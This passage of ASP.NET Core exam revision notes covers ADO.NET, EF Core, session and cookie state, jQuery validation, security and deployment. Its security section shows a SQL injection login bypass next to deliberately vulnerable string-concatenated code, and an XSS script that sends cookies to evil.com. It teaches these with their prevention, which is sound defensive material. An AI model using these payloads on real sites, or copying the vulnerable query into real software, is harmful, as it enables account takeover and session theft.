    cmd.Parameters.AddWithValue("@price", 1000);           // 3. parameter
    con.Open();                                            // 4. open
    using SqlDataReader dr = cmd.ExecuteReader();          // 5. run
    while (dr.Read())                                      // 6. read rows
        Console.WriteLine($"{dr["ID"]} {dr["NAME"]} {dr["PRICE"]}");
}
```

For 2079 B7, change the query to `SELECT * FROM MOVIE WHERE genre = @g` and the parameter to `"comedy"`.

### ADO.NET: insert and retrieve (2081 A3)

Table `FACULTY(Course_Name, CourseID, No_of_Semester, fee)` in database `IOST`:

```csharp
using Microsoft.Data.SqlClient;

class Program
{
    static string cs = "Server=.;Database=IOST;Trusted_Connection=True;TrustServerCertificate=True";

    static void Insert(string name, int id, int sem, decimal fee)
    {
        string sql = "INSERT INTO FACULTY (Course_Name, CourseID, No_of_Semester, fee) " +
                     "VALUES (@n, @id, @s, @f)";
        using SqlConnection con = new SqlConnection(cs);
        using SqlCommand cmd = new SqlCommand(sql, con);
        cmd.Parameters.AddWithValue("@n", name);
        cmd.Parameters.AddWithValue("@id", id);
        cmd.Parameters.AddWithValue("@s", sem);
        cmd.Parameters.AddWithValue("@f", fee);
        con.Open();
        int rows = cmd.ExecuteNonQuery();
        Console.WriteLine($"{rows} row inserted");
    }

    static void ShowFee(string name)
    {
        using SqlConnection con = new SqlConnection(cs);
        using SqlCommand cmd = new SqlCommand("SELECT fee FROM FACULTY WHERE Course_Name = @n", con);
        cmd.Parameters.AddWithValue("@n", name);
        con.Open();
        using SqlDataReader dr = cmd.ExecuteReader();
        while (dr.Read()) Console.WriteLine($"Fee: {dr["fee"]}");
    }

    static void Main()
    {
        Insert("CSIT", 1, 8, 900000);
        Insert("BCA", 2, 8, 600000);
        ShowFee("CSIT");
    }
}
```

### ORM and Entity Framework Core (2081 A3, 2081 B11, 2082 A3)

An ORM (Object Relational Mapper) maps classes to tables, objects to rows and properties to columns. EF Core is Microsoft's ORM for .NET.

**Tasks of an ORM:** mapping, generating SQL, tracking changes, managing relationships, transactions and migrations.

**Why it is needed:** C# works with objects and the database works with tables. An ORM bridges this mismatch and removes repeated SQL code.

| ADO.NET | Entity Framework Core |
| --- | --- |
| Write SQL by hand | LINQ generates SQL |
| Map rows to objects yourself | Automatic mapping |
| More code | Less code, faster development |
| SQL errors found at run time | LINQ checked at compile time |
| Faster execution | Slightly slower |
| Tied to one database's SQL | Change provider easily |
| Parameters must be added by hand | Parameterized by default |

### Data model and data context (2078 B8)

- **Data model (entity):** a class that represents a table.
- **Data context:** a class inheriting `DbContext`. It represents a session with the database, holds a `DbSet<T>` per table, tracks changes and saves them.

### Adding EF Core to a project

1. Install the provider and tools.
2. Create the model class.
3. Create the `DbContext` class.
4. Put the connection string in `appsettings.json`.
5. Register the context in `Program.cs`.
6. Run the migration.

```bash
dotnet add package Microsoft.EntityFrameworkCore.SqlServer
dotnet add package Microsoft.EntityFrameworkCore.Design
dotnet tool install --global dotnet-ef
dotnet ef migrations add Init
dotnet ef database update
```

```csharp
// Model
public class Employee
{
    public int EmployeeId { get; set; }          // primary key by convention
    public string Name { get; set; } = "";
    public decimal Salary { get; set; }
}

// Data context
public class AppDbContext : DbContext
{
    public AppDbContext(DbContextOptions<AppDbContext> options) : base(options) { }
    public DbSet<Employee> Employees { get; set; }
}

// Program.cs
builder.Services.AddDbContext<AppDbContext>(o =>
    o.UseSqlServer(builder.Configuration.GetConnectionString("Default")));
```

### EF Core CRUD (2078 A3)

```csharp
public class EmployeeService
{
    private readonly AppDbContext _db;
    public EmployeeService(AppDbContext db) { _db = db; }

    public void Create()
    {
        _db.Employees.Add(new Employee { EmployeeId = 3, Name = "John", Salary = 12000 });
        _db.SaveChanges();
    }
    public List<Employee> Read() { return _db.Employees.ToList(); }
    public void Update(int id, decimal salary)
    {
        var e = _db.Employees.Find(id);
        if (e != null) { e.Salary = salary; _db.SaveChanges(); }
    }
    public void Delete(int id)
    {
        var e = _db.Employees.Find(id);
        if (e != null) { _db.Employees.Remove(e); _db.SaveChanges(); }
    }
}
```

**Note for 2078 A3:** the question inserts `EmployeeId = 3` itself. SQL Server rejects that on an identity column, so add `[DatabaseGenerated(DatabaseGeneratedOption.None)]` above `EmployeeId`.

### EF Core with conditions (2080 A1)

Table `BAG(ID, Brand, Price, Date)`:

```csharp
public class Bag
{
    public int ID { get; set; }
    public string Brand { get; set; } = "";
    public decimal Price { get; set; }
    public DateTime Date { get; set; }
}
// the context has: public DbSet<Bag> Bags { get; set; }

// 1. Set price to 2000 for year 2022
foreach (var b in db.Bags.Where(b => b.Date.Year == 2022))
    b.Price = 2000;
db.SaveChanges();

// 2. Delete year 1981
db.Bags.RemoveRange(db.Bags.Where(b => b.Date.Year == 1981));
db.SaveChanges();

// 3. Brands with price over 500
var brands = db.Bags.Where(b => b.Price > 500).Select(b => b.Brand).ToList();
foreach (var x in brands) Console.WriteLine(x);
```

## Unit 6: State management (4 hrs)

This unit appears in every paper. Learn the client/server table, the session code and the two-page program.

### Why it is needed (2080 A2, 2081 B6)

HTTP is stateless: each request is independent, and the server remembers nothing between them. State management is the set of techniques that keep user data across requests, such as a login or a shopping cart.

**Advantages of stateless HTTP (2078 A3)**

- Simple server design, with no session data to keep.
- Scales well, because any server can answer any request.
- A failed request does not affect others.
- Less memory used per client.
- Responses are easier to cache.

| Client-side | Server-side |
| --- | --- |
| Cookies, query strings, hidden fields | Session, TempData, cache, `HttpContext.Items` |
| Stored in the browser or page | Stored on the server |
| Less secure, user can change it | More secure |
| Small size (about 4 KB per cookie) | Larger size |
| No server memory used | Uses server memory |

### Session state (2078 B9, 2082 B10)

Session stores data for one user on the server. The browser keeps only a session ID in a cookie. It ends after an idle timeout, 20 minutes by default.

```csharp
// Program.cs
builder.Services.AddDistributedMemoryCache();
builder.Services.AddSession(o => o.IdleTimeout = TimeSpan.FromMinutes(20));
// ...
app.UseSession();            // before mapping the controllers

// Controller
public IActionResult Set()
{
    HttpContext.Session.SetString("user", "Ram");
    HttpContext.Session.SetInt32("age", 22);
    return RedirectToAction("Get");
}
public IActionResult Get()
{
    string? user = HttpContext.Session.GetString("user");
    int? age = HttpContext.Session.GetInt32("age");
    return Content($"{user} {age}");          // Ram 22
}
public IActionResult Logout()
{
    HttpContext.Session.Clear();
    return RedirectToAction("Index");
}
```

### TempData, Session, ViewData (Model B9)

| Point | TempData | Session | ViewData / ViewBag |
| --- | --- | --- | --- |
| Lifetime | Until it is read, usually the next request | Until timeout or clear | Current request only |
| Survives redirect | Yes | Yes | No |
| Stored in | Cookie by default, or session | Server | Memory for the request |
| Use for | One-time message after redirect | Login, cart | Data from controller to view |

Use TempData for a message such as "Saved successfully" after a redirect. `Keep()` holds it for another request, and `Peek()` reads it without removing it.

```csharp
TempData["msg"] = "Saved successfully";
return RedirectToAction("Index");
// In the view: @TempData["msg"]
```

### HttpContext and cache (2080 A1, Model B10)

- **HttpContext:** holds all data for the current request: `Request`, `Response`, `Session`, `User`. `HttpContext.Items` shares data within one request.
- **Cache:** keeps frequently used data in memory so it is not fetched again. It is shared by all users, unlike session.
- **Benefits:** faster response, fewer database calls, better scalability.
- **Types:** in-memory, distributed (Redis, SQL Server), response caching.

For "caching client information and its uses", also mention the browser cache, controlled with `[ResponseCache(Duration = 60, Location = ResponseCacheLocation.Client)]`.

```csharp
// Program.cs: builder.Services.AddMemoryCache();
public class TimeController : Controller
{
    private readonly IMemoryCache _cache;
    public TimeController(IMemoryCache cache) { _cache = cache; }

    public IActionResult Index()
    {
        if (!_cache.TryGetValue("time", out string? v))
        {
            v = DateTime.Now.ToString();                       // costly work
            _cache.Set("time", v, TimeSpan.FromMinutes(5));
        }
        return Content(v!);
    }
}
```

### Cookies (2079 A2)

A cookie is a small piece of text the server asks the browser to store. The browser sends it back with every request. Session cookies end when the browser closes, and persistent cookies last until an expiry date.

**Uses:** keeping users logged in, remembering preferences such as theme, shopping carts, tracking and analytics.

```csharp
// Write
Response.Cookies.Append("theme", "dark", new CookieOptions
{
    Expires = DateTimeOffset.Now.AddDays(7),
    HttpOnly = true,      // JavaScript cannot read it
    Secure = true         // HTTPS only
});
// Read
string? theme = Request.Cookies["theme"];
// Delete
Response.Cookies.Delete("theme");
```

### Query string (2078 B12) and hidden field (2080 B8, 2081 B12)

| Query string | Hidden field |
| --- | --- |
| Data in the URL after `?` | Data in `<input type="hidden">` |
| Sent with GET | Usually sent with POST |
| Visible, can be bookmarked | Not shown, but visible in page source |
| Limited by URL length | No URL limit |
| `/Page/P2?name=Ram` | `<input type="hidden" name="name" value="Ram" />` |

Neither is secure, so never put passwords in them.

### Two-page program (2082 B7)

P1 sends a name to P2 by query string and by hidden field.

```csharp
public class PageController : Controller
{
    public IActionResult P1() { return View(); }

    [HttpGet]                                   // query string
    public IActionResult P2(string name)
    {
        ViewBag.Name = name;
        ViewBag.Source = "query string";
        return View("P2");
    }

    [HttpPost, ActionName("P2")]                // hidden field
    public IActionResult P2Post(string name)
    {
        ViewBag.Name = name;
        ViewBag.Source = "hidden field";
        return View("P2");
    }
}
```

```html
@* Views/Page/P1.cshtml *@
@{ var name = "Ram"; }
<a asp-controller="Page" asp-action="P2" asp-route-name="@name">Send by query string</a>

<form asp-controller="Page" asp-action="P2" method="post">
    <input type="hidden" name="name" value="@name" />
    <button type="submit">Send by hidden field</button>
</form>

@* Views/Page/P2.cshtml *@
<h3>Welcome @ViewBag.Name (from @ViewBag.Source)</h3>
```

## Unit 7: Client-side development (4 hrs)

Form validation is asked in every paper, usually with jQuery. Memorise the one program below and change the fields to fit the question.

### Client-side technologies

- **HTML** gives structure, **CSS** gives style and **JavaScript** gives behaviour.
- **jQuery** is a small JavaScript library for selecting elements, handling events, animation and AJAX. Basic form: `$(selector).action()`.
- Static files live in `wwwroot` and are served by `app.UseStaticFiles()`.

### Why validate forms (2078 B7)

- Correct and complete data is collected.
- Users get instant feedback.
- Fewer wasted requests reach the server.
- Bad data stays out of the database.

Client-side checks can be bypassed, so always validate again on the server with `ModelState.IsValid`.

### jQuery form validation (2079 A3, 2080 A2, 2081 B7, 2082 B8)

User name, password and phone must be filled, and the phone must have exactly 10 digits.

```html
<!DOCTYPE html>
<html>
<head>
  <script src="https://code.jquery.com/jquery-3.7.1.min.js"></script>
  <style>.error { color: red; }</style>
</head>
<body>
<form id="frm" method="post">
  User name: <input type="text" id="user" name="user" />
  <span class="error" id="eUser"></span><br />
  Password: <input type="password" id="pass" name="pass" />
  <span class="error" id="ePass"></span><br />
  Phone: <input type="text" id="phone" name="phone" />
  <span class="error" id="ePhone"></span><br />
  <button type="submit">Submit</button>
</form>

<script>
$(document).ready(function () {
  $("#frm").submit(function (e) {
    var ok = true;
    $(".error").text("");                         // clear old errors

    if ($("#user").val().trim() === "") {
      $("#eUser").text("User name is required"); ok = false;
    }
    if ($("#pass").val() === "") {
      $("#ePass").text("Password is required"); ok = false;
    }
    var phone = $("#phone").val().trim();
    if (phone === "") {
      $("#ePhone").text("Phone is required"); ok = false;
    } else if (!/^\d{10}$/.test(phone)) {
      $("#ePhone").text("Phone must be 10 digits"); ok = false;
    }
    if (!ok) e.preventDefault();                  // stop the submit
  });
});
</script>
</body>
</html>
```

**For the library question (2079 A3):** use student ID, name, email and book ID. Check that each is filled, and test the email with `/^[^\s@]+@[^\s@]+\.[^\s@]+$/`.

**With ASP.NET Core:** data annotations plus the jQuery Validation and Unobtrusive scripts do this without custom code. Include `_ValidationScriptsPartial` in the view:

```html
@section Scripts { <partial name="_ValidationScriptsPartial" /> }
```

### Validation in React (2078 B7)

React keeps input values in state and checks them on submit.

```jsx
import { useState } from "react";

function LoginForm() {
  const [name, setName] = useState("");
  const [error, setError] = useState("");

  const handleSubmit = (e) => {
    e.preventDefault();
    if (name.trim() === "") { setError("Name is required"); return; }
    setError("");
    alert("Submitted " + name);
  };

  return (
    <form onSubmit={handleSubmit}>
      <input value={name} onChange={(e) => setName(e.target.value)} />
      <span>{error}</span>
      <button type="submit">Submit</button>
    </form>
  );
}
export default LoginForm;
```

### Single page applications (2079 B6, 2080 B12, 2082 B12)

A single page application (SPA) loads one HTML page and then updates it with JavaScript, without full page reloads. Data comes from a Web API as JSON. Examples: Gmail, Facebook.

| Advantages | Disadvantages |
| --- | --- |
| Fast after first load | Slow first load |
| Feels like a desktop app | SEO needs extra work |
| Less server load | Needs JavaScript enabled |
| Same API can serve mobile apps | More exposed to XSS if careless |

### Angular vs React (Model B11)

| Angular | React |
| --- | --- |
| Full framework by Google | UI library by Meta |
| TypeScript | JavaScript with JSX |
| Two-way binding | One-way data flow |
| Works on the real DOM | Uses a virtual DOM |
| Routing, forms, HTTP built in | Extra libraries needed |
| Steeper learning curve | Easier to start |
| Suits large enterprise apps | Suits flexible, interactive UIs |

Both call the ASP.NET Core backend through a Web API.

## Unit 8: Securing applications (5 hrs)

Prepare two things: role, claim and policy code, and the four attacks with their prevention.

### Authentication vs authorization

| Authentication | Authorization |
| --- | --- |
| Who are you? | What may you do? |
| Happens first | Happens after authentication |
| Password, OTP, token | Roles, claims, policies |
| Failure: 401 | Failure: 403 |

### ASP.NET Core Identity (Model B12)

Identity is a membership system for registration, login, password hashing, roles, claims, external logins and two-factor authentication.

**Steps**

1. Add `Microsoft.AspNetCore.Identity.EntityFrameworkCore`.
2. Inherit the context from `IdentityDbContext`.
3. Register Identity in `Program.cs`.
4. Add `UseAuthentication()` before `UseAuthorization()`.
5. Run the migration.
6. Use `UserManager` and `SignInManager` in a controller.

```csharp
// Context
public class AppDbContext : IdentityDbContext<IdentityUser>
{
    public AppDbContext(DbContextOptions<AppDbContext> o) : base(o) { }
}

// Program.cs
builder.Services.AddIdentity<IdentityUser, IdentityRole>()
    .AddEntityFrameworkStores<AppDbContext>()
    .AddDefaultTokenProviders();
// ...
app.UseAuthentication();
app.UseAuthorization();

// Login action
[HttpPost]
public async Task<IActionResult> Login(string email, string password)
{
    var r = await _signIn.PasswordSignInAsync(email, password, false, false);
    if (r.Succeeded) return RedirectToAction("Index", "Home");
    ModelState.AddModelError("", "Invalid login");
    return View();
}
```

### Roles, claims and policies (2079 B4, 2080 B8, 2081 B8)

- **Role:** a group a user belongs to, such as Admin.
- **Claim:** a name-value fact about the user, such as `Department = HR`.
- **Policy:** a named rule made of one or more requirements on roles, claims or custom logic.

| Roles | Policies |
| --- | --- |
| Check group membership only | Check roles, claims or custom rules |
| `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "HROnly")]` |
| Simple, coarse | Flexible, fine grained |
| Role names repeated in code | Rule defined once in `Program.cs` |

```csharp
// Assign a role and a claim
if (!await roleManager.RoleExistsAsync("Admin"))
    await roleManager.CreateAsync(new IdentityRole("Admin"));
await userManager.AddToRoleAsync(user, "Admin");
await userManager.AddClaimAsync(user, new Claim("Department", "HR"));

// Define policies in Program.cs
builder.Services.AddAuthorization(o =>
{
    o.AddPolicy("HROnly", p => p.RequireClaim("Department", "HR"));
    o.AddPolicy("AdminOnly", p => p.RequireRole("Admin"));
});

// Use a policy
[Authorize(Policy = "HROnly")]
public IActionResult Salary() { return View(); }
```

### Securing controllers and actions: admin article code (2082 B12)

- `[Authorize]` on a controller protects all its actions.
- `[Authorize(Roles = "Admin,Editor")]` means either role.
- Two stacked `[Authorize]` attributes mean both are required.
- `[AllowAnonymous]` opens one action to everyone.

```csharp
[Authorize(Roles = "Admin")]                    // only Admin
public class ArticleController : Controller
{
    private readonly AppDbContext _db;
    public ArticleController(AppDbContext db) { _db = db; }

    [AllowAnonymous]                            // everyone can read
    public IActionResult Index() { return View(_db.Articles.ToList()); }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Create(Article a)
    {
        if (!ModelState.IsValid) return View(a);
        _db.Articles.Add(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Update(Article a)
    {
        _db.Articles.Update(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }

    [HttpPost, ValidateAntiForgeryToken]
    public IActionResult Delete(int id)
    {
        var a = _db.Articles.Find(id);
        if (a == null) return NotFound();
        _db.Articles.Remove(a);
        _db.SaveChanges();
        return RedirectToAction("Index");
    }
}
```

### The four attacks at a glance (2079 A2)

| Attack | What happens | Main prevention |
| --- | --- | --- |
| SQL injection | Input changes the SQL query | Parameterized queries, EF Core |
| XSS | Attacker's script runs in a victim's browser | Output encoding |
| CSRF | A logged-in user's browser sends an unwanted request | Anti-forgery token |
| Open redirect | A trusted link sends the user to a fake site | `Url.IsLocalUrl`, `LocalRedirect` |

For "vulnerabilities in web apps", also name broken authentication, sensitive data exposure and security misconfiguration.

### SQL injection (2078 A2, 2078 B10, 2079 B5, 2080 B7)

SQL injection happens when user input is joined directly into a SQL string.

**Causes:** string concatenation, no input validation, a database account with too many rights, and detailed error messages shown to users.

```csharp
// VULNERABLE
string sql = "SELECT * FROM Users WHERE Name='" + name + "' AND Pass='" + pass + "'";
```

**Scenario:** the attacker types `' OR '1'='1` as both name and password. The query becomes:

```sql
SELECT * FROM Users WHERE Name='' OR '1'='1' AND Pass='' OR '1'='1'
```

The condition is always true, so the attacker logs in without a password.

```csharp
// SAFE: parameters are treated as data, never as SQL
string sql = "SELECT * FROM Users WHERE Name=@n AND Pass=@p";
using SqlCommand cmd = new SqlCommand(sql, con);
cmd.Parameters.AddWithValue("@n", name);
cmd.Parameters.AddWithValue("@p", passHash);

// SAFE: EF Core parameterizes LINQ
var user = db.Users.FirstOrDefault(u => u.Name == name);
```

**Prevention:** parameterized queries, an ORM, parameterized stored procedures, input validation, a least-privilege database account, and generic error messages. Store password hashes, never plain passwords.

### Cross-site scripting, XSS (2079 A2, 2082 B9)

XSS injects a script into a page that other users open. Types: stored, reflected and DOM-based.

**Case:** an attacker posts this comment on a blog. Every visitor's browser runs it and sends their cookie to the attacker.

```html
<script>location='http://evil.com?c=' + document.cookie</script>
```

**How ASP.NET Core defends (output encoding):** Razor encodes every `@` expression. `<` becomes `&lt;` and `>` becomes `&gt;`, so the browser shows the script as text and does not run it.

```html
<p>@Model.Comment</p>              @* safe: encoded *@
<p>@Html.Raw(Model.Comment)</p>    @* dangerous: not encoded *@
```

- Avoid `Html.Raw` on user input.
- Use `HtmlEncoder`, `JavaScriptEncoder` and `UrlEncoder` when encoding in code.
- Validate input.
- Set cookies to `HttpOnly`.
- Add a Content Security Policy header.

### Cross-site request forgery, CSRF (2080 B12)

CSRF tricks a logged-in user's browser into sending a request the user did not intend. It works because cookies are sent automatically.

**Example:** a user logged in to a bank opens an attacker's page that auto-submits a hidden transfer form to the bank.

**Prevention:** the server puts a secret token in the form and checks it on POST. The attacker's page cannot know the token.

```html
<form asp-action="Transfer" method="post"> ... </form>   @* token added automatically *@
```

```csharp
[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Transfer(int amount) { return View(); }
```

Also use `SameSite` cookies, and never change data on GET.

### Open redirect (2078 B4, 2078 B12, 2081 B11)

An open redirect occurs when an app redirects to a URL taken from the request without checking it.

**Example:** `https://bank.com/login?returnUrl=http://bannk.com/login`. After a real login, the user lands on a fake page that asks for the password again.

```csharp
public IActionResult RedirectAfterLogin(string returnUrl)
{
    if (Url.IsLocalUrl(returnUrl)) return Redirect(returnUrl);
    return RedirectToAction("Index", "Home");
}
```

`LocalRedirect(returnUrl)` also works. It throws an exception if the URL is not local.

## Unit 9: Hosting and deployment (2 hrs)

This unit has only 2 teaching hours but is asked in every paper. The deployment steps, hosting models and Docker table are enough.

### Web servers

- **Kestrel (2081 B8):** the default, cross-platform web server inside every ASP.NET Core app. It is fast and lightweight, and supports HTTPS, HTTP/2 and WebSockets. It can face the internet directly or sit behind a reverse proxy.
- **IIS:** Microsoft's web server for Windows.
- **Nginx and Apache:** common Linux servers, used as reverse proxies in front of Kestrel.
- **Reverse proxy:** receives requests from the internet and forwards them to Kestrel. It adds load balancing, HTTPS handling, static file caching and an extra security layer.

Draw this flow: `Browser → Nginx / IIS / Apache (reverse proxy) → Kestrel → ASP.NET Core app`

### Two hosting models (2079 A3, 2079 B5)

| In-process | Out-of-process |
| --- | --- |
| App runs inside the IIS worker process (`w3wp.exe`) | App runs in its own `dotnet` process |
| Uses IIS HTTP Server | Uses Kestrel, IIS forwards requests |
| Faster, no extra network hop | Slower, because of the proxy step |
| Default with IIS since .NET Core 3.0 | Must be chosen |
| IIS only | Same idea works with Nginx and Apache |

```xml
<PropertyGroup>
  <AspNetCoreHostingModel>InProcess</AspNetCoreHostingModel>
</PropertyGroup>
```

### ASP.NET Core Module, ANCM (Model B13)

ANCM is a native IIS module that connects IIS to an ASP.NET Core app.

- **In-process:** it loads the .NET runtime inside `w3wp.exe` and passes requests to the app.
- **Out-of-process:** it starts the `dotnet` process, forwards requests to Kestrel and restarts it if it crashes.
- It is installed with the .NET Hosting Bundle and configured in `web.config`.

### Deployment steps (2078 A2, 2078 B11, 2080 A3, 2081 B4)

**On IIS (Windows)**

1. Build and test: `dotnet build`, `dotnet test`.
2. Publish: `dotnet publish -c Release -o ./publish`.
3. Turn on IIS in Windows Features.
4. Install the .NET Hosting Bundle and restart IIS.
5. Copy the published files to the server.
6. In IIS Manager, add a website that points to that folder.
7. Set the application pool to "No Managed Code".
8. Set the production connection string and browse the site.

**On Linux with Nginx**

1. Install the .NET runtime and Nginx.
2. Publish and copy files to `/var/www/myapp`.
3. Create a `systemd` service that runs `dotnet MyApp.dll`.
4. Configure Nginx to forward to Kestrel:

```nginx
server {
    listen 80;
    server_name example.com;
    location / {
        proxy_pass http://localhost:5000;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }
}
```

5. Restart Nginx and open the site.

### Docker and containerization (2078 B4, 2079 B12)

Containerization packs an app with its runtime, libraries and settings into one unit that runs the same everywhere. Docker is the most popular tool for it.

- **Dockerfile:** text file with build instructions.
- **Image:** read-only template built from the Dockerfile.
- **Container:** a running instance of an image.
- **Registry:** a store for images, such as Docker Hub.

**Benefits:** same behaviour on every machine, fast start, isolation, easy scaling, suits microservices.

```dockerfile
FROM mcr.microsoft.com/dotnet/sdk:8.0 AS build
WORKDIR /src
COPY . .
RUN dotnet publish -c Release -o /app

FROM mcr.microsoft.com/dotnet/aspnet:8.0
WORKDIR /app
COPY --from=build /app .
ENTRYPOINT ["dotnet", "MyApp.dll"]
```

```bash
docker build -t myapp .
docker run -p 8080:8080 myapp
```

### Virtual machine vs container (2082 B11)

| Virtual machine | Docker container |
| --- | --- |
| Virtualizes hardware | Virtualizes the operating system |
| Has a full guest OS | Shares the host kernel |
| Runs on a hypervisor | Runs on the Docker engine |
| Size in GB | Size usually in MB |
| Starts in minutes | Starts in seconds |
| Stronger isolation | Lighter isolation |
| Few per host | Many per host |
| Use for different OSes | Use for microservices and CI/CD |

### Publishing to Azure (Model B14)

1. Create an Azure account and sign in.
2. In Visual Studio, right-click the project and choose Publish.
3. Choose Azure, then Azure App Service.
4. Create or select the App Service, resource group and plan.
5. Click Publish, and the site opens at an `azurewebsites.net` address.

From the command line, run `az login`, then `az webapp up --name myapp --runtime "DOTNETCORE:8.0"`. The portal also offers scaling, HTTPS, logs and deployment slots.

## Past questions and where to find the answers

Questions are shortened here. Read the full wording in the [question bank](https://hamrocsit.com/semester/sixth/ncc/question-bank/).

### Section A (long)

| Year | Question | Unit |
| --- | --- | --- |
| 2082 A1 | Lambda types, async file read, benefits | 1 |
| 2082 A2 | Capturing Razor output, features for dynamic HTML | 4 |
| 2082 A3 | Need for ORM, ADO.NET components, books over 1000 | 5 |
| 2081 A1 | Collection vs generics, attribute parameters, custom exception | 1 |
| 2081 A2 | Creating a controller, rendering HTML with Razor | 4 |
| 2081 A3 | EF vs ADO.NET, FACULTY insert and fee | 5 |
| 2080 A1 | Caching, EF Core on BAG | 6, 5 |
| 2080 A2 | Managing state, jQuery validation | 6, 7 |
| 2080 A3 | Partial and sealed, delegates and events, deployment | 1, 9 |
| 2079 A1 | Web form purpose, collections and generics | 2, 1 |
| 2079 A2 | Cookies, vulnerabilities, XSS case | 6, 8 |
| 2079 A3 | Hosting models, jQuery library form | 9, 7 |
| 2078 A1 | Struct vs enum, custom exception | 1 |
| 2078 A2 | Build, run, deploy, SQL injection program | 2, 9, 8 |
| 2078 A3 | Stateless HTTP, EF insert | 6, 5 |

### Section B (short)

| Year | Questions and units |
| --- | --- |
| 2082 | B4 JSON (4), B5 architecture (2), B6 read response (3), B7 two pages (6), B8 jQuery (7), B9 XSS encoding (8), B10 partial class and session (1, 6), B11 VM vs Docker (9), B12 SPA and admin role (7, 8) |
| 2081 | B4 deploy (9), B5 MVC (3), B6 state (6), B7 jQuery (7), B8 roles, policies, Kestrel (8, 9), B9 DI life cycle (4), B10 Employee classes (1), B11 ORM and open redirect (5, 8), B12 polymorphism, hidden field (1, 6) |
| 2080 | B4 MVC (3), B5 controller (4), B6 adapter and routing (5, 4), B7 SQL injection (8), B8 claims, policy, hidden field (8, 6), B9 service types (4), B10 generics (1), B11 tag helpers (4), B12 lambda, CSRF, SPA (1, 8, 7) |
| 2079 | B4 roles, claims, policies (8), B5 SQL injection and hosting (8, 9), B6 SPA and server-side strategies (7, 6), B7 MOVIE (5), B8 .NET vs ASP.NET, testing (2), B9 HTTP and MVC (3), B10 DI (4), B11 tag helper, Razor (4), B12 lambda, Docker, delegates (1, 9, 1) |
| 2078 | B4 open redirect, Docker (8, 9), B5 attributes, architecture (1, 2), B6 HTTP messages (3), B7 validation, React (7), B8 data model, context, routing (5, 4), B9 session (6), B10 SQL injection (8), B11 deploy (9), B12 LINQ, open redirect, query string (1, 8, 6) |

## Final revision checklist

Tick an item only when you can write it without looking.

### Programs to write from memory

- [ ] Generic class with constructor, member variable, property and method
- [ ] Custom exception for an invalid subject
- [ ] Delegate and event with publisher and subscriber
- [ ] Employee, Engineer, Doctor with overriding
- [ ] Async file read
- [ ] Controller, model and Razor view
- [ ] DI: interface, class, registration, constructor injection
- [ ] ADO.NET select with a parameter, and insert
- [ ] EF Core: model, context, add, update, delete, filter
- [ ] Session set and get
- [ ] Two pages with query string and hidden field
- [ ] jQuery validation with a 10-digit phone
- [ ] SQL injection: vulnerable and safe versions
- [ ] Role and policy authorization

### Diagrams to draw from memory

- [ ] .NET compilation: source, MSIL, CLR, native code
- [ ] MVC request flow
- [ ] Reverse proxy to Kestrel

### Tables to write from memory

- [ ] Abstract class vs interface vs sealed class
- [ ] Generic vs non-generic collections
- [ ] ADO.NET vs EF Core
- [ ] Client-side vs server-side state
- [ ] Transient, scoped, singleton
- [ ] Roles vs policies
- [ ] In-process vs out-of-process
- [ ] Virtual machine vs container
